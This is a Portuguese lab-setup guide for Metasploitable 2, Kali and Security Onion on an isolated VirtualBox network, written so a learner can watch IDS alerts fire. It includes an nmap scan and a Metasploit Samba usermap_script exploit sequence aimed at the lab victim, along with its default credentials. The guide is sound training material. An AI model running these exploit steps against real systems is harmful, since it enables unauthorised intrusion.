# 🎯 Configurando Metasploitable 2 para Laboratório

## 📋 Passo a Passo Completo

### 1. Importar o Metasploitable no VirtualBox

1. Abra o VirtualBox
2. Clique em **"Novo"** (ou "New")
3. Configure:
   - **Nome:** Metasploitable2
   - **Tipo:** Linux
   - **Versão:** Ubuntu (64-bit)
   - **RAM:** 512 MB (suficiente)
   - **Disco:** Use o arquivo `.vmdk` que você baixou (escolha "Usar um arquivo de disco rígido virtual existente")

---

### 2. Configurar a Rede

**CRÍTICO:** A rede deve ser configurada corretamente para o Security Onion monitorar.

#### No Metasploitable:
1. Clique com botão direito → **Configurações** → **Rede**
2. **Adaptador 1:**
   - ✅ Habilitar placa de rede
   - Conectado a: **Rede Interna**
   - Nome: **labnet**

#### No Kali (verificar):
1. **Adaptador 1:** Rede Interna "Whonix" (para anonimato)
2. **Adaptador 2:** Rede Interna "labnet" (para atacar o lab)

#### No Security Onion (IMPORTANTE):
1. **Adaptador 1:** NAT (para internet)
2. **Adaptador 2:**
   - ✅ Habilitar placa de rede
   - Conectado a: **Rede Interna**
   - Nome: **labnet**
   - **Modo Promíscuo:** **Permitir Tudo** ⚠️ (Isso é essencial!)

---

### 3. Ligar o Metasploitable

1. Ligue a VM
2. Faça login:
   - **Usuário:** `msfadmin`
   - **Senha:** `msfadmin`

3. Descubra o IP:
```bash
ifconfig
```

Anote o IP (provavelmente algo como `10.152.152.X`).

---

### 4. Testar Conectividade

No **Kali**, execute:

```bash
# Pingar o Metasploitable
ping [IP-do-Metasploitable]

# Exemplo:
ping 10.152.152.15
```

Se funcionar, você está pronto!

---

### 5. Fazer um Ataque de Teste

No **Kali**, execute:

```bash
# Scan de portas
nmap -sV 10.152.152.15

# Explorar vulnerabilidade do Samba
msfconsole -q
use exploit/multi/samba/usermap_script
set RHOST 10.152.152.15
exploit
```

---

### 6. Ver os Alertas no Security Onion

1. Acesse `https://10.152.152.9` no navegador
2. Vá em **"Alerts"**
3. Aguarde 2-3 minutos
4. Você verá alertas como:
   - `ET SCAN Nmap Scripting Engine`
   - `GPL EXPLOIT Samba trans2open overflow attempt`

---

## ⚠️ Checklist de Configuração de Rede

- [ ] Metasploitable: Rede Interna "labnet"
- [ ] Kali Adaptador 2: Rede Interna "labnet"
- [ ] Security Onion Adaptador 2: Rede Interna "labnet" + **Modo Promíscuo: Permitir Tudo**
- [ ] Todas as VMs conseguem se pingar

---

## 🎯 Topologia Final

```
┌─────────────┐
│    Kali     │ (Atacante)
│ 10.152.152.11│
└──────┬──────┘
       │
       │ Rede Interna "labnet"
       │
       ├──────────────┬──────────────┐
       │              │              │
┌──────▼──────┐ ┌────▼─────┐ ┌──────▼──────┐
│Metasploitable│ │ Security │ │   Outras    │
│ (Vítima)    │ │  Onion   │ │     VMs     │
│10.152.152.15│ │ (Monitor)│ │             │
└─────────────┘ └──────────┘ └─────────────┘
                (Modo Promíscuo)
```

---

## 🚀 Próximos Passos

Depois de configurar, siga o guia:
`/home/projects/scrap/guia_security_onion_primeiros_passos.md`
